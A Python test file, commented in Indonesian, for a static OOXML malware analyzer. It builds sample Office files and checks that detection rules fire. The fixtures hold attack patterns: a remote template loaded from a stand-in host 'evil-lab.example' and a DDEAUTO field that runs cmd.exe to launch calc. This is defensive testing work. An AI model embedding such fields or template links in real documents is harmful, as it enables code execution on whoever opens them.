"""Tes parser OOXML statis (Langkah 5).

Mencakup DOCX bersih, DOCX remote template (T3), XLSX stub makro + hidden + link eksternal (T4),
DOCX dengan field DDE uji, dan arsip rusak.
"""

from __future__ import annotations

from pathlib import Path
from zipfile import ZipFile

from analyzer.parsers.ooxml import analyze


def _write_zip(path: Path, files: dict[str, str | bytes]) -> Path:
    with ZipFile(path, "w") as zf:
        for name, data in files.items():
            if isinstance(data, str):
                data = data.encode("utf-8")
            zf.writestr(name, data)
    return path


def _content_types_main() -> str:
    return (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
        '<Default Extension="xml" ContentType="application/xml"/>'
        '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>'
        "</Types>"
    )


def _docx_rels(target: str = "word/document.xml") -> str:
    return (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        f'<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="{target}"/>'
        "</Relationships>"
    )


def _core_props(*, creator: str = "", last_modified_by: str = "") -> str:
    return f"""<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties"
 xmlns:dc="http://purl.org/dc/elements/1.1/"
 xmlns:dcterms="http://purl.org/dc/terms/"
 xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance">
  <dc:creator>{creator}</dc:creator>
  <cp:lastModifiedBy>{last_modified_by}</cp:lastModifiedBy>
  <dcterms:created xsi:type="dcterms:W3CDTF">2026-01-01T00:00:00Z</dcterms:created>
  <dcterms:modified xsi:type="dcterms:W3CDTF">2026-01-02T00:00:00Z</dcterms:modified>
</cp:coreProperties>"""


def _app_props(*, app: str = "Microsoft Office Word", company: str = "") -> str:
    return f"""<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Properties xmlns="http://schemas.openxmlformats.org/officeDocument/2006/extended-properties"
 xmlns:vt="http://schemas.openxmlformats.org/officeDocument/2006/docPropsVTypes">
  <Application>{app}</Application>
  <Company>{company}</Company>
  <AppVersion>16.0000</AppVersion>
</Properties>"""


def make_clean_docx(path: Path) -> Path:
    return _write_zip(
        path,
        {
            "[Content_Types].xml": _content_types_main(),
            "_rels/.rels": _docx_rels(),
            "word/document.xml": """<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body><w:p><w:r><w:t>Halo dunia</w:t></w:r></w:p></w:body>
</w:document>""",
            "docProps/core.xml": _core_props(creator="Ani", last_modified_by="Ani"),
            "docProps/app.xml": _app_props(app="LibreOffice", company="Contoh"),
        },
    )


def make_t3_remote_template_docx(path: Path) -> Path:
    return _write_zip(
        path,
        {
            "[Content_Types].xml": _content_types_main(),
            "_rels/.rels": _docx_rels(),
            "word/document.xml": """<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body><w:p><w:r><w:t>Invoice</w:t></w:r></w:p></w:body>
</w:document>""",
            "word/_rels/settings.xml.rels": """<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1"
    Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate"
    Target="http://evil-lab.example/tpl/invoice.dotm"
    TargetMode="External"/>
</Relationships>""",
            "word/settings.xml": """<?xml version="1.0" encoding="UTF-8"?>
<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"/>""",
        },
    )


def make_t4_xlsx(path: Path) -> Path:
    return _write_zip(
        path,
        {
            "[Content_Types].xml": """<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>
</Types>""",
            "_rels/.rels": """<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>
</Relationships>""",
            "xl/workbook.xml": """<?xml version="1.0" encoding="UTF-8"?>
<x:workbook xmlns:x="http://schemas.openxmlformats.org/spreadsheetml/2006/main"
 xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <x:sheets>
    <x:sheet name="Sheet1" sheetId="1" r:id="rId1"/>
    <x:sheet name="Data" sheetId="2" state="hidden" r:id="rId2"/>
  </x:sheets>
</x:workbook>""",
            "xl/_rels/workbook.xml.rels": """<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLink"
    Target="http://data.contoh.example/feed" TargetMode="External"/>
</Relationships>""",
            # Stub vbaProject.bin (placeholder teks, bukan makro nyata) - sesuai prototipe/AGENTS.
            "xl/vbaProject.bin": b"stub-vba-project-bukan-makro-nyata",
        },
    )


def make_dde_docx(path: Path) -> Path:
    return _write_zip(
        path,
        {
            "[Content_Types].xml": _content_types_main(),
            "_rels/.rels": _docx_rels(),
            "word/document.xml": """<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p><w:r><w:instrText>DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/k calc.exe"</w:instrText></w:r></w:p>
  </w:body>
</w:document>""",
        },
    )


def rule_ids(result) -> list[str]:
    return [f.rule_id for f in result.findings]


def test_docx_bersih_tanpa_temuan_berbahaya(tmp_path: Path) -> None:
    path = make_clean_docx(tmp_path / "bersih.docx")
    result = analyze(path)

    assert result.kind == "ooxml"
    assert result.rules_version == "2026-12-step7-1"
    assert result.findings == ()
    keys = {m.key for m in result.meta}
    assert "author" in keys
    assert "company" in keys


def test_t3_remote_template(tmp_path: Path) -> None:
    path = make_t3_remote_template_docx(tmp_path / "t3.docx")
    result = analyze(path)

    ids = rule_ids(result)
    assert "off.template" in ids
    finding = next(f for f in result.findings if f.rule_id == "off.template")
    assert finding.severity == "critical"
    assert "T1221" in finding.attack
    assert "evil-lab.example" in finding.evidence

    ioc_pairs = {(i.type, i.value) for i in result.iocs}
    assert ("domain", "evil-lab.example") in ioc_pairs


def test_t4_xlsx_macro_hidden_external_link(tmp_path: Path) -> None:
    path = make_t4_xlsx(tmp_path / "t4.xlsx")
    result = analyze(path)

    ids = rule_ids(result)
    # T4 prototipe/AGENTS: makro + sheet hidden + link eksternal.
    assert "off.macro" in ids
    assert "off.hidden" in ids
    assert "off.extlink" in ids

    macro = next(f for f in result.findings if f.rule_id == "off.macro")
    assert macro.severity == "critical"
    assert "vbaProject.bin" in macro.evidence

    hidden = next(f for f in result.findings if f.rule_id == "off.hidden")
    assert "Data" in hidden.evidence

    ext = next(f for f in result.findings if f.rule_id == "off.extlink")
    assert "data.contoh.example" in ext.evidence

    ioc_pairs = {(i.type, i.value) for i in result.iocs}
    assert ("domain", "data.contoh.example") in ioc_pairs


def test_dde_field_detected(tmp_path: Path) -> None:
    path = make_dde_docx(tmp_path / "dde.docx")
    result = analyze(path)

    assert "off.dde" in rule_ids(result)
    dde = next(f for f in result.findings if f.rule_id == "off.dde")
    assert dde.severity == "high"
    assert "T1559.002" in dde.attack


def test_arsip_rusak_tidak_crash(tmp_path: Path) -> None:
    path = tmp_path / "rusak.docx"
    path.write_bytes(b"PK\x03\x04ini bukan zip valid tapi punya header")
    result = analyze(path)

    assert result.kind == "ooxml"
    assert isinstance(result.findings, tuple)
    # tidak crash; boleh kosong
    assert result.rules_version == "2026-12-step7-1"


def test_namespace_tidak_jadi_ioc(tmp_path: Path) -> None:
    path = make_clean_docx(tmp_path / "ns.docx")
    result = analyze(path)
    values = {i.value for i in result.iocs}
    assert not any("schemas.openxmlformats.org" in v for v in values)
    assert not any("purl.org" in v for v in values)
    assert not any("w3.org" in v for v in values)
